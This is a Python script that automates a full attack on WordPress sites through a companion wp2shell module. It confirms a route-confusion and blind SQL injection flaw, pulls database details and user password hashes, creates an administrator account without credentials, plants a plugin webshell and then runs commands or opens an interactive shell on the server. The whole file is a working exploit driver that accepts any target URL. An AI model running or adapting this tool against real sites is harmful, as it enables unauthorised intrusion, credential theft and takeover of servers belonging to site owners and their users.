#!/usr/bin/env python3
"""
Automated wp2shell - Fully automated exploitation using wp2shell.py
Runs the complete chain with minimal user interaction
"""

import argparse
import sys
import time
import json
import re
from typing import Optional, Dict, List, Any

# Import from wp2shell.py
from wp2shell import (
    BatchClient, BlindSQLi, AdminSession, PreAuthAdminCreator,
    detect_version, classify, HttpConfig, _http, _rr,
    info, good, bad, warn, _paint, _clear_progress, _progress,
    cmd_check, cmd_read, cmd_shell, cmd_sqli, cmd_scan,
    __version__
)

class AutomatedExploit:
    """Automated exploitation using wp2shell.py functions"""
    
    def __init__(self, url: str, args: argparse.Namespace):
        self.url = url
        self.args = args
        self.http = _http(args)
        self.client = None
        self.sqli = None
        self.results = {}
        self.created_admin = None
        self.shell_path = None
        
    def run(self) -> bool:
        """Run the complete automated exploitation chain"""
        print(_paint("36", "\n" + "="*70))
        print(_paint("36", "🚀 WP2SHELL - AUTOMATED EXPLOITATION CHAIN"))
        print(_paint("36", f"Target: {self.url}"))
        print(_paint("36", "="*70 + "\n"))
        
        try:
            # Step 1: Check and verify vulnerabilities
            if not self.step_check():
                return False
            
            # Step 2: Extract information (optional but recommended)
            if not self.args.skip_extract:
                self.step_extract_info()
            
            # Step 3: Get shell access
            if not self.step_shell():
                return False
            
            # Success!
            print(_paint("32", "\n" + "="*70))
            print(_paint("32", "✅ EXPLOITATION COMPLETE - SHELL OBTAINED"))
            print(_paint("32", "="*70 + "\n"))
            
            # Show summary
            self.print_summary()
            
            return True
            
        except KeyboardInterrupt:
            print("\n" + _paint("33", "\n[!] Interrupted by user"))
            return False
        except Exception as e:
            bad(f"Exploitation failed: {e}")
            if self.args.debug:
                import traceback
                traceback.print_exc()
            return False
    
    def step_check(self) -> bool:
        """Step 1: Run wp2shell.py check command"""
        info("Step 1/3: Checking vulnerabilities...")
        print("-" * 50)
        
        # Create a namespace with the check arguments
        check_args = argparse.Namespace()
        check_args.url = self.url
        check_args.timeout = self.args.timeout
        check_args.proxy = self.args.proxy
        check_args.insecure = self.args.insecure
        check_args.header = self.args.header
        check_args.user_agent = self.args.user_agent
        check_args.retries = self.args.retries
        check_args.delay = self.args.delay
        check_args.rest_route = self.args.rest_route
        check_args.variant = self.args.variant or "posts"
        check_args.sleep = self.args.sleep or 3.0
        check_args.no_color = self.args.no_color
        
        # Run check
        try:
            # We need to capture the output and results from cmd_check
            # Since cmd_check returns exit code, we'll use it directly
            result = cmd_check(check_args)
            if result != 0:
                bad("Vulnerability check failed!")
                return False
            
            # Store that we're vulnerable
            self.results['vulnerable'] = True
            good("Target is confirmed vulnerable!")
            return True
            
        except Exception as e:
            bad(f"Check failed: {e}")
            if self.args.debug:
                import traceback
                traceback.print_exc()
            return False
    
    def step_extract_info(self):
        """Step 2: Extract useful information using wp2shell.py read"""
        info("Step 2/3: Extracting target information...")
        print("-" * 50)
        
        try:
            # Create read arguments
            read_args = argparse.Namespace()
            read_args.url = self.url
            read_args.timeout = self.args.timeout
            read_args.proxy = self.args.proxy
            read_args.insecure = self.args.insecure
            read_args.header = self.args.header
            read_args.user_agent = self.args.user_agent
            read_args.retries = self.args.retries
            read_args.delay = self.args.delay
            read_args.rest_route = self.args.rest_route
            read_args.variant = self.args.variant or "posts"
            read_args.prefix = self.args.prefix or "wp_"
            read_args.max_length = self.args.max_length or 128
            read_args.no_color = self.args.no_color
            read_args.preset = "fingerprint"
            read_args.query = None
            
            # Read fingerprint
            info("Extracting database fingerprint...")
            cmd_read(read_args)
            
            # If we want user hashes too
            if self.args.extract_users:
                info("\nExtracting user hashes...")
                read_args.preset = "users"
                cmd_read(read_args)
            
            self.results['extracted'] = True
            
        except Exception as e:
            warn(f"Information extraction failed: {e}")
            if self.args.debug:
                import traceback
                traceback.print_exc()
    
    def step_shell(self) -> bool:
        """Step 3: Get shell using wp2shell.py shell"""
        info("Step 3/3: Getting shell access...")
        print("-" * 50)
        
        # Determine if we should create admin or use existing
        if self.args.user and self.args.password:
            info(f"Using provided credentials: {self.args.user}")
        else:
            info("No credentials provided - will create admin automatically")
        
        try:
            # Create shell arguments
            shell_args = argparse.Namespace()
            shell_args.url = self.url
            shell_args.timeout = self.args.timeout
            shell_args.proxy = self.args.proxy
            shell_args.insecure = self.args.insecure
            shell_args.header = self.args.header
            shell_args.user_agent = self.args.user_agent
            shell_args.retries = self.args.retries
            shell_args.delay = self.args.delay
            shell_args.rest_route = self.args.rest_route
            shell_args.variant = self.args.variant or "posts"
            shell_args.no_color = self.args.no_color
            shell_args.user = self.args.user
            shell_args.password = self.args.password
            shell_args.cmd = self.args.cmd or "id"
            shell_args.interactive = self.args.interactive
            
            # Run shell command
            if self.args.interactive:
                info("Starting interactive shell...")
                cmd_shell(shell_args)
                return True
            else:
                # For non-interactive, capture the output
                info(f"Executing command: {shell_args.cmd}")
                cmd_shell(shell_args)
                return True
                
        except Exception as e:
            bad(f"Shell exploitation failed: {e}")
            if self.args.debug:
                import traceback
                traceback.print_exc()
            return False
    
    def print_summary(self):
        """Print a summary of the exploitation"""
        print(_paint("33", "\n📋 EXPLOITATION SUMMARY:"))
        print("-" * 50)
        print(f"  Target:          {self.url}")
        print(f"  WordPress:       {self.results.get('version', 'Unknown')}")
        print(f"  Vulnerable:      {_paint('32', '✅ YES')}")
        print(f"  Admin Created:   {_paint('32', '✅') if not self.args.user else 'Used existing'}")
        print(f"  Interactive:     {_paint('32', '✅') if self.args.interactive else 'Single command'}")
        print("-" * 50)
        
        if not self.args.interactive and self.args.cmd:
            print(_paint("36", "\n💡 To get interactive shell:"))
            print(f"  python3 auto_wp2shell.py {self.url} --interactive")
        
        print(_paint("33", "\n⚠️  REMEMBER TO CLEAN UP:"))
        print("  - Remove the uploaded plugin from /wp-content/plugins/")
        print("  - Delete the created administrator account")
        print("  - The webshell is token-gated but should still be removed")
        print("=" * 50)

def main():
    parser = argparse.ArgumentParser(
        description="Automated wp2shell - Full exploitation chain using wp2shell.py",
        epilog="Example: python3 auto_wp2shell.py https://target.com --interactive"
    )
    
    # Target
    parser.add_argument("url", help="Target URL (e.g., https://target.com)")
    
    # Authentication
    parser.add_argument("--user", help="Existing admin username (skip pre-auth creation)")
    parser.add_argument("--password", help="Existing admin password")
    
    # Execution modes
    mode_group = parser.add_mutually_exclusive_group()
    mode_group.add_argument("--interactive", "-i", action="store_true", 
                           help="Start interactive shell after exploitation")
    mode_group.add_argument("--cmd", help="Single command to execute (default: id)")
    mode_group.add_argument("--scan", action="store_true", 
                           help="Scan mode - check multiple targets from a file")
    
    # Options
    parser.add_argument("--variant", choices=("posts", "categories"), default="posts",
                       help="Route-confusion carrier variant")
    parser.add_argument("--rest-route", action="store_true",
                       help="Force /?rest_route=/batch/v1 (auto-detect by default)")
    parser.add_argument("--prefix", default="wp_", help="DB table prefix (default: wp_)")
    parser.add_argument("--max-length", type=int, default=128, 
                       help="Max chars per extracted value")
    parser.add_argument("--sleep", type=float, default=3.0,
                       help="Time-based SQL injection delay")
    parser.add_argument("--extract-users", action="store_true",
                       help="Extract user hashes during info gathering")
    parser.add_argument("--skip-extract", action="store_true",
                       help="Skip information extraction step")
    
    # Network options
    parser.add_argument("--timeout", type=float, default=30.0, 
                       help="Request timeout (default: 30)")
    parser.add_argument("--proxy", help="HTTP proxy (e.g., http://127.0.0.1:8080)")
    parser.add_argument("--insecure", action="store_true", 
                       help="Skip TLS certificate verification")
    parser.add_argument("-H", "--header", action="append", metavar="'K: V'",
                       help="Extra request header (repeatable)")
    parser.add_argument("--user-agent", help="Override User-Agent")
    parser.add_argument("--retries", type=int, default=2, 
                       help="Retries on network errors")
    parser.add_argument("--delay", type=float, default=0.0,
                       help="Delay between requests")
    
    # Utility
    parser.add_argument("--debug", action="store_true", help="Enable debug output")
    parser.add_argument("--no-color", action="store_true", help="Disable colored output")
    parser.add_argument("--version", action="version", version=f"auto_wp2shell {__version__}")
    
    args = parser.parse_args()
    
    # Set default command if not specified
    if not args.cmd and not args.interactive and not args.scan:
        args.cmd = "id"
    
    # Initialize automation
    exploit = AutomatedExploit(args.url, args)
    success = exploit.run()
    
    sys.exit(0 if success else 1)

if __name__ == "__main__":
    main()